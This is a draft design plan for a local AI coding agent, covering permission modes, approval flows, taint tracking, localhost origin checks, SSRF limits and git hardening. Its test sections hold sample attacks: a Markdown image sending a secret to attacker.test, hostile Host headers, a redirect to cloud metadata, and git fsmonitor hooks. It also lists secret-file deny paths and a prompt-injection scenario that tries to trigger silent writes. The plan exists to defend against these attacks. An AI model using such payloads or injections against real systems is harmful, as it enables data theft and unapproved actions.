# flisk-sh/code: Plan v0.4 (lean-first)

Status: draft for owner review. Supersedes v0.3. flisk-sh/code does not exist yet. No repo, issue, PR, ADR file or plan file was written. Review IDs: R0 to R4 are reviews[0..4] of the v0.3 review run, and j is the 0-based index in each review's remaining_issues.

## 0. Scope, anti-goals, and limits kept

Goal: a lean local coding agent with a task sidebar, transcript, read tools, a read-only Git panel, a Goal panel (text and checklist), and a composer with permission mode, model display and effort selector. It runs on the user's machine.

Anti-goals: many workspaces, patch files, exact-pinned Electron, native modules, effect or DI frameworks, committed generated files, a second test runner, several CI workflows, deploy coupling, PTY or terminal emulator, Bun, T3-style bloat. rust-anything is excluded by the brief.

Hard budgets kept: at most 3 workspaces, 0 patches, no native modules.

T3 figures (read-only gh, 2026-12-02): 40 workspace package.json files, 47 patch files, 6,719 test-named files, 29 workflow YAML files on main. v0.3's "28" was wrong. The Actions API shows 30 active workflows, which is a different measure. The 40 and 47 figures were not re-checked. Re-measure with one stated method before citing any of them externally.

## 1. Budgets (budget/budget.json, scripts/check-budget.mjs, read-only)

Caps are read from the base branch's budget.json and check-budget.mjs (git show origin/main:...). A PR cannot loosen its own caps. All caps are provisional until M0 exit calibration (ratchet, rule 23).

| Metric | Cap | Target | Rule and note |
|---|---|---|---|
| package.json files, including root | 4 | root + 2 | Rule 9. Every non-root one must appear in pnpm-workspace.yaml |
| Direct runtime deps (`dependencies`) | 12 | 8-10 | Rule 1. Six listed: react, react-dom, react-markdown, zod, one diff lib, one highlight lib. Up to 3 more with PR justification |
| Runtime lockfile closure (walk from runtime deps) | 120, hard 150 | M0 measured +15% | Rule 2. pnpm v9 lockfile walk |
| Dev lockfile closure | 600 | | Rule 2 |
| Total lockfile packages | 700 | | Rule 3 |
| Duplicate versions | 5 | | Rule 4 |
| Runtime packages with install scripts | 0 | | Rule 5. Dev allowlist of up to 5 named packages |
| Lockfiles | 1, at root | | Rule 6 |
| Patch count (sum) | 0 | | Rule 7. Counts patches/, tracked *.patch and *.diff, patchedDependencies, overrides, resolutions, packageExtensions |
| Native code markers | 0 | | Rule 8. *.node, binding.gyp, Cargo.toml, *.rs, *.swift, *.kt, *.java, *.c, *.cc, *.h |
| Production source files (ts, tsx, js, mjs, jsx under packages and app; no tests or generated) | 150 at M1 | 90-120 | Rule 10 (replaces 300) |
| Production LOC (non-blank, non-comment) | 10,000 | 6,000 | Rule 11 |
| Test files | 60 at M1 | | Rule 12 |
| Test LOC divided by production LOC | 1.5 | | Rule 13. Blocks test bloat without banning tests |
| Test runners | Vitest only | | Rule 14. Any other runner needs ADR-122 |
| Generated files | 0 | | Rule 15 |
| Core LOC over an explicit glob list | 2,000 | 1,500 | Rule 16. Globs: packages/core/src/{loop.ts,gate.ts,provider.ts,env.ts,safety.ts,journal.ts,tools/**}. The earlier ~900 estimate (section 15) is unmeasured and is not used for gating |
| Web dist, gzip level 9 (JS and CSS, same build as release) | 350 KB total, 300 KB entry | set at M0 | Rule 17. Source maps 0 |
| Workflow files (.github/workflows/*.yml) | 1 (ci.yml) | | Rule 18. `pull_request_target` banned |
| Idle RSS (macOS, Linux) | report-only to M2, then 150 MB | | Rule 19 |
| node_modules size, cold install time | report only | | Rule 19 |

Governance (rules 20-23):
- CODEOWNERS on budget/, scripts/check-budget.mjs, pnpm-lock.yaml, package.json, .github/workflows/ and patches/. Maintainer approval required. Owner names the owners (section 13).
- The budget-increase label can be applied only by a maintainer. The check verifies the labeler from the event log or a separate required status. Authors cannot apply it.
- After M0 exit, each cap is set to measured value plus stated headroom. Caps never rise without the label.

## 2. Shape

Two workspaces, one loopback host, two loopback origins (ADR-101, ADR-105).

```
package.json                  root: pnpm; scripts dev build test typecheck lint budget
packages/core/                WORKSPACE 1: loop, gate, tools, journal, provider, schemas
  src/loop.ts                 runAgent(task): messages + schemas -> stream -> tool_use -> gate -> exec -> tool_result
  src/gate.ts                 pure gate(call, mode, taintState, resolvedPath, denyResult) -> auto | card | deny. No IO
  src/tools/                  R: read_file, list_dir, search, git_read. W: write_file, edit_file, run_command (M2); git_write, web_fetch (M3)
  src/journal.ts              pre-image journal, tmp-file rename writes
  src/provider.ts             Anthropic /v1/messages client against flisk-inference (section 5)
  src/env.ts                  child env allowlist: PATH, LANG, TERM, TMPDIR
  src/safety.ts               fence() and SAFETY, copied from chat/src/safety.js with source commit noted
app/                          WORKSPACE 2: CLI, servers, UI
  bin/flisk-code.ts           starts chat server on 127.0.0.1:<port>, approval server on 127.0.0.1:<port2>, opens browser
  server/                     Node http + SSE; Host, Origin, cookie checks (section 7); approval route (the only minter)
  approval/                   static approval page on the second origin, own CSP
  web/                        React (Vite). react-markdown, no raw HTML, image override (section 7)
budget/budget.json
scripts/check-budget.mjs
.github/workflows/ci.yml      the only workflow (section 9)
```

Workspace 3 is reserved and needs a new ADR. No connectors, broker, git or tokens folders.

Test driver: Vitest only. The image-egress test (section 7, test a) runs as a Vitest jsdom DOM assertion plus a CSP header assertion. Playwright is not used unless the owner accepts ADR-122.

## 3. MVP and parity

In MVP:
- One project folder chosen by the user. One provider: flisk-inference (others came later, such as [ADR-136](../adr/0136-nexus-fireworks-provider.md)).
- Chat. The server shim returns a whole reply as SSE, so the UI shows it when complete. There is no token-level streaming in MVP (section 5).
- Task list and session restore, stored as JSON in the app data dir (M1). One running task at a time.
- Composer:
  - Permission mode: Plan and Ask. Autonomous is decided by ADR-115.
  - Model: read-only display of the served model id from each response. Until PR6 lands it shows "may fall back to third-party models" (section 5). A picker is N/A with one provider.
  - Effort: a UX-labelled selector that sets max_tokens to one of 256, 512 or 1024 (provisional). The client caps at 1024. The server clamp at 4096 is not relied on.
- Goal panel (M1): text goal and checklist in task JSON. No automation.
- Git panel (M1): read-only status, log, diff viewer through git_read (section 10).
- Transcript step grouping and minimal keyboard shortcuts (send, cancel, mode toggle, panel focus), both M1.
- R tools (M1), W tools with cards (M2), run_command (M2), undo for file writes (M2), git_write and web_fetch (M3).

Out of MVP, each with a section 14 row:
- Connectors and gateway (ADR-108, M5). Skills (ADR-112). Terminal and PTY (ADR-114: none until a separate pure-JS ADR).
- Sign-in and device flow (paste-key only, ADR-106).
- Full access mode (not before a sandbox ADR). Windows (after M4). Mobile, marketing site, Electron or Tauri, auto-update.

## 4. Milestones

Two engineers, unconfirmed by the owner. Total 16 calendar weeks (2 + 4 + 5 + 3 + 2). The total excludes UI sizing. UI is sized at M0 exit. Re-plan at M0 exit if staffing is one engineer.

| Milestone | Wk | Scope | Exit (all must pass) | ADRs |
|---|---|---|---|---|
| M0 Spike and skeleton | 2 | Repo; ci.yml; budget script with provisional caps; Vitest in CI from day one; server skeleton: 127.0.0.1 bind, Host and Origin checks, cookie exchange (D3); paste-key stored 0600; G1 spike: 10 scripted tasks through /v1/messages, with time-to-first-token and inter-chunk thresholds (owner sets values), a stop_reason max_tokens check, and a recorded cassette with a drift check; decision log format; named fallback model and re-plan trigger | G1 passes, or M0 stops and re-plans (ADR-107). G2: hostile-origin suite green (section 7). G3: key never appears in logs, responses or UI. G4: budget green. Caps calibrated. Owner items 1, 2 and 10 (section 13) recorded | 101, 102, 106, 107, 110, 111, 121 |
| M1 Read-only agent | 4 | Plan mode with R-only schema; R tools with fd-based path containment (O_NOFOLLOW), secret deny list, best-effort result redaction, context limits (section 6); git_read with G1-G6 (section 10); read-only Git panel and diff viewer; Goal panel; composer selectors; Markdown per section 7; task JSON persistence and restore; transcript grouping; shortcuts; 60-case corpus with expected-outcome schema; first-run disclosure; PR1 and PR2 live in flisk-inference | Corpus 100% correct. No W call executes in Plan. Git tests (a), (b), (e), (f) green on macOS and Ubuntu. Read-only dogfood on 2 repos for 3 days with no secret in transcripts. PR1 and PR2 live. Dogfood limited to 5 named keys | 103, 104, 116, 117, 120 |
| M2 Write, run, cards | 5 | write_file, edit_file (card in Ask; Autonomous per ADR-115); run_command carded: argv array, shell:false, cwd fixed to project root, env allowlist, process-group kill on cancel, interpreter -c and -e denied, best-effort output redaction, card shows argv and cwd; approval origin split (ADR-105); minter only in approval route; pre-image journal in app data dir; file-only undo; task-scoped taint (T1-T2); decision log written by main; injection suite run in Ask, Autonomous and multi-turn variants | Corpus 100%. Undo byte-identical on 200 random write and edit cases; undo refuses if the file changed since the write and deletes files the agent created. Injection suite: zero silent writes in every case. Approval tests (a) to (e) green. The agent runs the project's own test command under a card end to end on 2 repos | 105, 114, 115, 118, 119 |
| M3 Git writes, web, sandbox | 3 | git_write cards: add; commit with --no-verify and hooksPath=/dev/null (card: "repo hooks are not run"); commit identity comes from app settings, passed by the wrapper, never by the model; checkout and branch carded and marked not undoable. web_fetch carded (section 8). Autonomous only if ADR-115 keeps auto writes and the injection suite passes in Autonomous. OS sandbox decision for run_command (sandbox-exec or bubblewrap) recorded as ADR or accepted residual | Egress and SSRF corpus green. Sandbox decision recorded. Autonomous injection suite green, if Autonomous ships | 113, 119 |
| M4 Release | 2 | Node SEA, the only named packaging method; macOS and Linux; signed artifact with owner's signing identity, or a stated trust model; macOS install path (Gatekeeper) stated; release workflow decision (section 13) | Fresh-machine install runs the agent on a sample repo. Signature verified in the release step. A checksum alone is not accepted | 110, 120 |

Cut lines, in order:
1. Autonomous mode (keep Ask and Plan).
2. Goal panel (keep composer and task list).
3. Windows (already deferred). Then web_fetch and git_write slip past M4.
4. Task persistence beyond JSON files.
5. run_command moves to M3. The agent cannot run tests before M3 under this cut.

## 5. Inference (flisk-inference, read-only facts and asks)

Facts from flisk-sh/flisk-inference main at 0c07b84 (read-only; code reads, not tests):
- /v1/messages is served by Workers AI (Mistral Small 3.1 24B). anthropic.ts agentUpstream falls back to OpenRouter on any exception, not only quota, and resends the full prompt to third-party models. Confirmed by reading.
- Streaming is a shim: messageAsEvents converts a complete completion to SSE. No cache_control, no streamed tool-input deltas. Tool calls arrive as complete blocks.
- Agent calls record neurons 0 with own:true and skip the shared day totals. The DAILY_NEURONS pre-check is not applied on /v1/messages (portal.ts ~335-349). Agent calls spend the shared Workers AI allowance unrecorded. Reading confirms this; a test is pending (PR1).
- AGENT_DAILY_LIMIT=2000 is one global env value, enforced per key. Lowering it cuts all users. Per-key values need code.
- Keys: maxActiveKeys is 10 per GitHub user. ALLOWED_LOGINS is unset, so sign-in is open. Effective agent ceiling: users x 10 x 2000 requests per day.
- The per-minute limiter is an in-memory Map per isolate (portal.ts:128).
- /api/* requires the fi_session cookie; a Bearer key gets 401. Never call /api/usage.
- Issue flisk-sh/flisk-inference#33 (open): every /v1 request loads all users, keys and 30 days of usage from D1. Issues 23 and 24 are closed.

Auth: one paste-key (fi-...). Stored 0600 under the app data dir; no keychain. Validation: GET /v1/models returns 200. Acquisition: the user creates the key in the flisk-inference console with a GitHub session and pastes it into the app. The app shows these steps. The key is sent only by the provider module as a Bearer token. The UI never receives it.

Asks (none filed yet; filing is an owner action before M1):
- PR1 (ask I3, blocks any dogfood beyond the owner). On /v1/messages, pre-check against DAILY_NEURONS using the dearest rate and 4096 max output. Return 429 with the reset time when over budget. Record neurons via a new addNeurons method without incrementing the shared request count. Test: fake AI binding, small budget, expect 429. Touches portal.ts, d1-store.ts, file-store.ts.
- PR2 (ask I1). GET /v1/usage with a Bearer key: this key's requests today and its agent limit; shared requests and neurons today with limits; tokens today. Add agentPerDay to /api/config. Touches portal.ts.
- PR3. On cancelled streams, count the call with a worst-case estimate (meterStream counts only in flush). Move count_tokens below the per-minute check.
- PR4. Clamp max_tokens to at least 1 on all paths. Add the prelude token estimate. Reserve the worst case with a conditional D1 update before the call (fixes the check-then-act race).
- PR5 (optional, owner). AGENT_DAILY_NEURONS sub-budget, counted separately so agent calls cannot starve shared traffic. Needs a counter row or migrations/0004.
- PR6 (ask I6). Response header naming the actual backend (workers-ai or openrouter) on /v1/messages. Until it lands, the client cannot detect fallback.
- I2 (per-key token cap): deferred. Needs a per-key column and a migration. Request caps exist only on /v1/messages; /v1/chat/completions has only the shared cap.
- I4 = issue #33. Land before more reads, and before any dogfood beyond the owner.
- I5 (OpenAI spill off): config-only (unset OPENAI_API_KEY). It is global, not per key, and it affects chat too. Owner decision (section 13).

Rule for M1 (one rule only): M1 exit requires PR1 and PR2 live. Dogfood is limited to 5 named keys by agreement, because AGENT_DAILY_LIMIT is global. The per-key token cap is deferred.

Client-side measures (no server change). These are UX guardrails, not cost control. Server caps are the real limits.
- Send explicit max_tokens between 1 and 1024. Never negative. Effort maps inside this range.
- Send at most the newest 4 images.
- Pre-flight with POST /v1/messages/count_tokens for a per-task input ceiling. It records no request.
- Local ledger "counted by this app", self-cap 300 requests per day (owner may tune). Not reliable across devices.
- On 429: "resets at 00:00 UTC" means sleep until UTC midnight. "requests per minute" means back off 60 s. Do not rely on retry-after, which agent 429s do not send.
- stop_reason max_tokens means the reply is truncated. Tool calls in a truncated reply are rejected, not run. The card says "truncated".
- Model display: "may fall back to third-party models" until PR6 lands.
- The per-task token ceiling counts tokens from usage fields. It is not neurons. Billing (hosted vs BYO and the shared neuron pool) is an owner decision (section 13). No BYO provider path ships without it.

Gate G1 (M0): TTFT and inter-chunk thresholds (values from owner), a truncation check at max_tokens, and a named fallback model. If G1 fails, M0 stops and re-plans. ADR-107 records the result.

## 6. Permission model

Tool classes:
- R (read, auto in all modes): read_file, list_dir, search, git_read.
- W: write_file, edit_file, run_command (M2), git_write and web_fetch (M3). publish is removed.

MVP mode matrix (the only one):

| Tool | Plan | Ask | Autonomous (only if shipped; ADR-115) |
|---|---|---|---|
| R tools | auto | auto | auto |
| write_file, edit_file | absent from schema | card | card (recommended). Auto only if T3 holds and owner keeps it |
| Any write to an execution-sensitive path (all modes) | absent | card | card |
| run_command | absent | card (argv, cwd) | card |
| git_write (M3) | absent | card | card |
| web_fetch (M3) | absent | card (full URL, pinned IP) | card |

Execution-sensitive paths (always carded, added in v0.4): .git/** (writes denied outright, G4), .github/**, Makefile, package.json, lockfiles, .npmrc, .envrc, .gitattributes, and any script the project runs.

Plan mode: the model sees only R schemas. A W call emitted anyway gets deny and is logged. Plan is a session value the model cannot change.

Gate (ADR-103): gate(call, mode, taintState, resolvedPath, denyResult) returns auto, card or deny. It is pure. The loop resolves the path before calling the gate and opens the file by file descriptor. The tool acts on that same descriptor. This removes the check-then-open race (R1.10, R4.14).

Taint (ADR-115), rules T1-T5:
- T1: taint is task-scoped and sticky. Any result carrying file content (read_file, search hits, list_dir names, git diff, show or log text), any web_fetch result, any run_command output, and any git output sets taint to tainted.
- T2: taint clears only by an explicit user action in the UI, logged to the decision log, or by starting a new task. The model cannot clear it.
- T3: gate auto for a write is allowed only if mode = Autonomous AND taint clean AND path inside root AND not on the deny set AND not execution-sensitive. Otherwise card.
- T4: practical effect: auto writes are possible only before the first file read of a task. Recommended for MVP: no auto writes in Autonomous until a taint model is proven. Owner decides (section 13).
- T5: the injection suite runs in Ask and Autonomous, plus a multi-turn variant where injection is read in turn 1 and the write is tried in turn 3. Zero silent writes. A model claiming "the user approved" in text does not change taint or approval state.

Approvals (ADR-105): minted only by the approval route on the second origin. 128-bit id, bound to SHA-256 of the canonical payload, single use, 10-minute expiry. The loop receives only approved or denied for each call. An import rule (dependency-cruiser) forbids any path from packages/core loop or tools to the minter module. A static test asserts this (test d). This is a code boundary inside one process; the residual is recorded in ADR-105.

Approval origin: a second loopback origin, 127.0.0.1:<port2>, with its own per-launch secret. The secret reaches the approval page only through the launch URL fragment. The page reads it and clears it with history.replaceState. It is never in a cookie, model input or the chat origin. Cookies are not port-scoped, so the approval server ignores all cookies. Approve and deny: POST application/json with the header X-Approval-Nonce and body {approvalId, payloadSha256, nonce}. A stale payloadSha256 is rejected. Single use. No Access-Control-Allow-Origin on any response, so cross-origin pages fail preflight. Form and text/plain posts are rejected. The approval page renders card text from the server record only, never from model Markdown. Its CSP header is exactly: default-src 'none'; script-src 'self'; style-src 'self'; connect-src 'self'; img-src 'none'; form-action 'none'; base-uri 'none'; frame-ancestors 'none'. The isTrusted check is UX only, not a control.

Secret handling (ADR-117):
- Path deny list: .ssh, .aws, .config/gh, .npmrc, .netrc, .env, keychain paths, and the app data dir (paste-key, journal, task JSON, decision log).
- Best-effort result redaction on known key shapes (fi-, ghp_, github_pat_, AKIA, PEM blocks) and the exact stored paste-key value. This is not a complete control; the residual is accepted in ADR-117.

Context limits (provisional; calibrate in M1 dogfood): read_file returns at most 400 lines or 32 KB per call, with offset. search returns at most 100 hits. list_dir returns at most 500 entries. Conversation keeps the last 20 turns plus tool summaries. Truncation is shown to the user.

Undo (M2, file writes only):
- Journal: pre-image of each write_file and edit_file, in the app data dir. Denied to tools by path rule. Residual: an approved run_command can still write there (ADR-119).
- Undo refuses if the file changed since the write (content hash vs post-image). Undo deletes files the agent created.
- git_write, run_command and web_fetch are not journaled and are marked "not undoable" on their cards.

run_command (M2, ADR-114): argv array; shell:false; no sh -c, no eval; interpreter -c and -e denied; cwd fixed to project root; env allowlist PATH, LANG, TERM, TMPDIR; HOME absent; GH_TOKEN and provider keys never passed; process-group kill on cancel. Residual (ADR-119): an approved command can read ~/.ssh, ~/.config/gh and ~/.npmrc, and its output returns to model context. Accepted until the M3 OS sandbox decision.

Decision log (ADR-118): append-only JSON lines in the app data dir, written only by main. Records approval ids, payload hashes, decisions, taint clears, run_command argv and cwd, web_fetch targets, and mode changes. Format in M0. Gate test in M2. git_write entries added in M3.

## 7. Security baseline (ADR-121, M0 gates)

Host and origin (per launch):
- D1: Host header must exactly equal 127.0.0.1:<boundPort> or localhost:<boundPort> on every route, including static assets and SSE. Missing Host, trailing dot, other names, or other ports get 403 with no CORS headers. One canonical host name per launch; the other redirects to it, because cookies are per host name.
- D2: Origin must exactly equal http://127.0.0.1:<port> or http://localhost:<port> on every mutating request and on the SSE connection. Origin null or absent gets 403. Sec-Fetch-Site must be same-origin or none.
- D3 (token exchange): the page reads the launch fragment and POSTs the token to /session, Origin checked. The server sets an HttpOnly; SameSite=Strict; Path=/ cookie and marks the token consumed. SSE and mutating routes require that cookie. The fragment is cleared with replaceState. No token in any URL or query string. SSE and mutations without the cookie get 401.

Chat CSP (all chat routes): default-src 'self'; script-src 'self'; img-src 'none'; connect-src 'self'; form-action 'none'; base-uri 'none'.

Markdown (ADR-101):
- react-markdown with no rehype-raw. Keep the default urlTransform, which passes only http, https and mailto. Assert it in a test.
- Image override: img renders as a plain anchor showing the full URL, rel='noreferrer noopener', target='_blank'. No img element is ever emitted for model content. No srcset or picture.
- Raw HTML in model output is rendered as text.
- No dangerouslySetInnerHTML anywhere (lint rule).
- No server route echoes query parameters as content-type-bearing resources.

Keys: only the server process holds the paste-key. ADR-106 is worded accordingly: a same-user process can read the 0600 file. That exposure is accepted, not "only holder".

Tests:
- (a) Vitest jsdom: render ![x](https://attacker.test/?d=SECRET) and assert no img element. The CSP header test asserts img-src 'none' on the chat route.
- (b) raw img HTML in model output renders as text.
- (c) header test: the chat CSP string is exact.
- (d) srcset and picture never appear in rendered output.
- Hostile-origin suite (in CI on both OS jobs): Host evil.test, localhost.evil.test, 127.0.0.1.nip.io, absent Host, other port, Origin null, Origin http://evil.test on POST and SSE, all 403. Static route with bad Host: 403. Cookie without token exchange: 401 on SSE. Missing token: 403.
- Approval (ADR-105): (a) a test page on another localhost port POSTs to approve and gets no CORS grant, approval still pending. (b) stale payloadSha256 rejected. (c) replay of an approved id rejected. (d) static test: no import path from loop or tools to the minter. (e) the served CSP header matches exactly.

## 8. web_fetch (M3, ADR-113)

Card shows the full URL and the resolved pinned IP. DNS is resolved once. Denied targets: loopback, link-local (169.254/16, fe80::/10), RFC1918, CGNAT 100.64/10, ULA fc00::/7, multicast, 0.0.0.0. The connection goes to the pinned IP with the original Host header, so there is no second lookup. Each redirect hop is re-checked, at most 5 hops. Denied targets are never fetched. GET query strings are egress and are shown on the card. Results are tainted (T1).

Tests: rebinding simulation (resolver returns a public IP first, then 127.0.0.1; exactly one lookup; denied or pinned). Redirect to 169.254.169.254 denied.

## 9. CI and lint

ci.yml, at most 4 jobs:
- lint: lint, typecheck, and the budget step (section 1).
- test: matrix macos-latest and ubuntu-latest. Vitest includes the 60-case corpus, hostile-origin suite, Markdown and CSP tests, approval tests, git tests (a) (b) (e) (f) with a fixture repo, and an assertion of the git version.
- build: matrix. CLI build, bundle measurement, no source maps.
- No pull_request_target anywhere.

Lint and static rules: no dangerouslySetInnerHTML. Import rule: no path from packages/core loop or tools to the minter module.

## 10. Git helper (ADR-116)

- G1: every agent git call goes through one wrapper that prepends `-c core.fsmonitor=false -c core.hooksPath=/dev/null -c core.pager=cat -c core.untrackedCache=false`. For diff and show it adds `--no-ext-diff --no-textconv`. It sets env GIT_CONFIG_NOSYSTEM=1, GIT_CONFIG_GLOBAL=/dev/null, GIT_ATTR_NOSYSTEM=1, GIT_TERMINAL_PROMPT=0, GIT_OPTIONAL_LOCKS=0, and an env allowlist.
- G2: before any git_read, the wrapper reads .git/config and .gitattributes. It refuses with an error card if it finds core.fsmonitor, core.sshCommand, core.hooksPath, any diff.*.textconv or diff.*.command, any filter.* driver, or any include or includeIf. This covers filter drivers, which -c cannot neutralize.
- G3: git_read argv is a zod schema with a per-subcommand flag allowlist (read-only subcommands only). Reject -c, --config-env, --git-dir, --work-tree, --output, --ext-diff, --textconv, and any '-' token in a revision position. Use --end-of-options before revisions. For show <rev>:<path>, the path is checked against the secret deny list.
- G4: write_file, edit_file and any write under .git/** are denied in every mode by a gate path rule.
- G5: git_write commit runs with --no-verify and hooksPath=/dev/null.
- G6: the model never supplies -c, env or config.

Tests:
- (a) fixture repo with core.fsmonitor set to touch a marker. A Plan-mode git_read status must not create the marker, or must be refused by G2.
- (b) same for diff.<driver>.textconv on diff.
- (c) .git/hooks/pre-commit marker absent after an approved commit (M3).
- (d) write_file to .git/config is denied in Autonomous.
- (e) `git diff --output=x` and `-c` in argv are rejected by the schema.
- (f) CI matrix asserts the git version and reruns (a) and (b).

The flags were checked locally with git 2.39.5 only. The CI matrix is the pinned-version test.

## 11. Repo and distribution rules

- Two workspaces: packages/core and app. The web UI is inside app/web.
- No Effect, DI container, ORM or GraphQL codegen. Schemas use zod.
- No node-pty, keychain, browser-secret or other native module. No Bun (ADR-111). Runtime is Node LTS.
- No vendored copies. Ported code is copied once with a header naming the source commit.
- Private-repo code is not copied into a distributed app (ADR-110).
- gh CLI: not a special path. From M2, `gh` runs only as a carded run_command. The app never reads gh tokens. ~/.config/gh is on the deny list.

## 12. Auth

MVP: paste-key only (ADR-106). No sign-in screen, no device flow, no PKCE. Connectors and any sign-in come in M5 (ADR-108, ADR-109).

## 13. Owner decisions (blockers)

1. Staffing: two engineers assumed. Needed before M0 exit.
2. Repo visibility and distribution (ADR-110). Blocks M4.
3. Autonomous auto writes (ADR-115). Recommended: none in MVP.
4. Residual acceptances: ADR-105 (approval code boundary and click residual), ADR-106 (same-user key exposure), ADR-117 (secrets), ADR-119 (run_command reaches same-user secrets until sandbox).
5. Hosted vs BYO billing, and the shared neuron pool unit (R4.7).
6. Fallback model name if G1 fails. The trigger is set; the name is not.
7. CODEOWNERS members and who may apply budget-increase (rules 20-21).
8. Release: signing identity; whether release uses a second workflow (needs cap change) (M4).
9. flisk-inference operator: ALLOWED_LOGINS, maxActiveKeys, unsetting OPENROUTER_API_KEY and OPENAI_API_KEY (both global), acceptance of PR1 to PR6 and filing of issues.
10. UI sizing at M0 exit.
11. G1 thresholds (values).
12. Test costing and the test budget for dogfood.

## 14. ZCode parity disposition

| Feature | Disposition |
|---|---|
| Model picker | M1 read-only display (one provider) |
| Effort control | M1 selector, max_tokens 1-1024, UX label |
| Goal panel | M1 text and checklist; automation dropped (cut line 2) |
| Git panel | M1 read-only; git_write cards M3 |
| Transcript step grouping | M1 |
| Keyboard shortcuts | M1 minimal set |
| Terminal panel | Dropped (no PTY, ADR-114) |
| Skills | Deferred to M5 (ADR-112) |
| Multi-agent collaboration | Dropped for MVP; needs an ADR to return |
| Branch execution | Deferred beyond M5; only git_write branch in M3 |
| Command palette | Dropped for MVP |
| Remote dev | Dropped (localhost only) |
| Automations | Dropped for MVP |
| Idle tasks | Dropped for MVP |
| Full access mode | Dropped (not before a sandbox ADR) |

## 15. Reuse and size

- chat/src/safety.js (6 lines): fence() and SAFETY, copied with source-commit note.
- run-my-agents services/app/board/src/kitchen/store.ts (34 lines): JsonStore with tmp-file rename writes; data dir passed in.
- Not reused: chat/src/loop.js (1,137 lines; JSON-action protocol), run-my-agents containers.ts (external agent, not an in-process gate), chat/src/model.js (OpenAI shape; the Anthropic parser is new), flisk-skills install.sh, flisk-tools.
- Size: runAgent about 250 lines. Core total is budgeted at 1,500 target, 2,000 cap (rule 16). The earlier ~900 estimate is retired as unmeasured.

## 16. Contradictions fixed in v0.4

- Taint: "same turn" and "session" both replaced by task-scoped sticky (T1).
- Decision log: v0.3 put it in M3 and also in an M2 gate. Now written in M2, extended in M3.
- Runtime deps: 15 cap vs "6 of 15" replaced by 12 cap (rule 1).
- Source files: 300 cap replaced by 150 at M1 (rule 10).
- Core lines: 1,500 target vs ~900 estimate; target 1,500, cap 2,000, estimate retired.
- Shell: M3 pipe shell replaced by run_command in M2 (argv, shell:false).
- Effort range: parity said "server clamps at 4096", inference said 1 to 1024. Client now caps at 1024.
- Dogfood: "I2 required" vs "5 keys" replaced by one rule: PR1 and PR2 live; 5 named keys.
- AGENT_DAILY_LIMIT lowered per key: not possible; removed.
- Client ceiling and counter: described as cost control; now labelled UX guardrails.
- G1 "streamed text": measures thresholds; real streaming is not claimed.
- CI jobs: budget check runs as a step in lint (4 jobs total).
- Test runner: Playwright would be a second runner; not used unless ADR-122.
- ADR-107 and section 14 cited withdrawn ADR-024; replaced by ADR-109 live-gap note.
- Publish row and Full access column removed from matrix.
- Gate purity vs containment: gate takes a resolved path; tool uses fd.
- Approval cookie: approval server ignores cookies (cookies are not port-scoped).

## 17. ADRs (one decision each; Proposed until gate passes)

| ADR | Decision | Status | Gate to Accept |
|---|---|---|---|
| 101 | Local web app and CLI on 127.0.0.1; no Electron or Tauri M0-M4 | Proposed | G2 green; owner accepts |
| 102 | Budgets in budget.json; growth needs maintainer label and CODEOWNERS | Proposed | Budget green on skeleton; M0 calibration |
| 103 | Two tool classes R and W; pure gate on resolved path and taint | Proposed | 60-case corpus 100% |
| 104 | Plan = R-only schema; gate denies W if emitted | Proposed | Plan corpus test |
| 105 | Approval UI on second loopback origin with own secret; nonce POST; minter only in approval route | Proposed | Tests (a)-(e); owner accepts code-boundary residual |
| 106 | Paste-key in 0600 file under app data dir; same-user exposure accepted; no keychain | Proposed | G3; owner accepts |
| 107 | Inference contract: Workers AI shim; asks PR1-PR6; no prompt caching | Proposed | G1 result; PR1 and PR2 live before M1 exit |
| 108 | Connectors deferred to M5; no app-held connector tokens in MVP | Proposed | M5 gate |
| 109 | (M5) Approval and login model; records live gaps: GET pending, approve route | Proposed, not MVP | Connectors and login owners sign off |
| 110 | Repo visibility and distribution: no private-repo copy in distributed app | Proposed | Owner decision before M0 exit |
| 111 | Node LTS, Vitest, no Bun in app | Proposed | CI green |
| 112 | No skills in MVP | Proposed | M5 decision |
| 113 | web_fetch is W (carded); GET query is egress; DNS pinning and deny ranges | Proposed | M3 egress and SSRF corpus |
| 114 | run_command: argv array, shell:false, carded, M2; no PTY | Proposed | M2 exit |
| 115 | Autonomous auto writes and taint model T1-T5 | Proposed | Owner decision; injection suite in Autonomous |
| 116 | Git helper execution: wrapper, flags, refusal list, G4 write denial | Proposed | Git tests (a)-(f) on CI matrix |
| 117 | Secrets: path deny list, best-effort redaction, accepted residual | Proposed | Owner accepts residual |
| 118 | Decision log and journal: location, sole writer, contents | Proposed | M2 gate test |
| 119 | Residual: approved run_command reaches same-user secrets and app data dir until OS sandbox | Proposed | M3 sandbox decision (ADR or accepted residual) |
| 120 | Egress and model routing: fallback off for Flisk keys; first-run disclosure; backend header | Proposed | PR6, config, owner |
| 121 | Host, Origin, cookie exchange; DNS rebinding checks | Proposed | G2 hostile-origin suite |
| 122 | Optional: Playwright as named browser driver for egress test | Proposed, optional | Owner accepts or does not |

v0.2 and v0.3 ADRs withdrawn as before (002, 012, 016, 019, 024, 025). v0.3 ADRs 105, 107, 108, 114 and 117 are replaced by the rows above.

## 18. v0.3 review issues: disposition (79 items)

Key: Resolved = fixed in v0.4 text. Deferred = named owner or milestone. Dropped = removed from scope.

| ID | Issue | Disposition | Reason or where |
|---|---|---|---|
| R0.0 | Budgets count not weight | Resolved | Rules A2, A3, F17, H19 |
| R0.1 | Test files unbudgeted | Resolved | Rules 12, 13 |
| R0.2 | Patch gate reads only patches/ | Resolved | Rule 7 |
| R0.3 | Author-applied label; budget editable in same PR | Resolved | Rules 20-22 |
| R0.4 | Line budget names no file set | Resolved | Rule 16 glob list |
| R0.5 | Release under-specified; second repo; packaging unnamed | Deferred | M4 SEA; owner decides workflow vs cap (13.8) |
| R0.6 | Release verification weak; notarization | Deferred | M4 needs signature and Gatekeeper path; owner signing identity |
| R0.7 | Git config escape | Resolved | ADR-116 G1-G6; execution-sensitive paths carded |
| R0.8 | Key and state location on no deny list | Resolved | App data dir on deny list; ADR-106 reworded; ADR-119 residual |
| R0.9 | Markdown image egress | Resolved | Section 7 img override; img-src none |
| R0.10 | Auth mechanism missing | Resolved | D3 cookie exchange, ADR-121 |
| R0.11 | Data egress to third-party routers | Resolved | Fallback off; PR6; M1 disclosure; ADR-120 |
| R0.12 | Secrets in ordinary files | Resolved | Best-effort redaction; accepted residual ADR-117 |
| R0.13 | Undo does not cover git_write | Resolved | Undo file-only; other tools marked not undoable |
| R0.14 | ADR discipline | Resolved | One decision per ADR; section 17 split |
| R0.15 | Dead matrix rows (publish, full access) | Resolved | Removed from matrix |
| R0.16 | Scope gap: model, effort, transcript, shortcuts | Resolved | Sections 3 and 14; M1 |
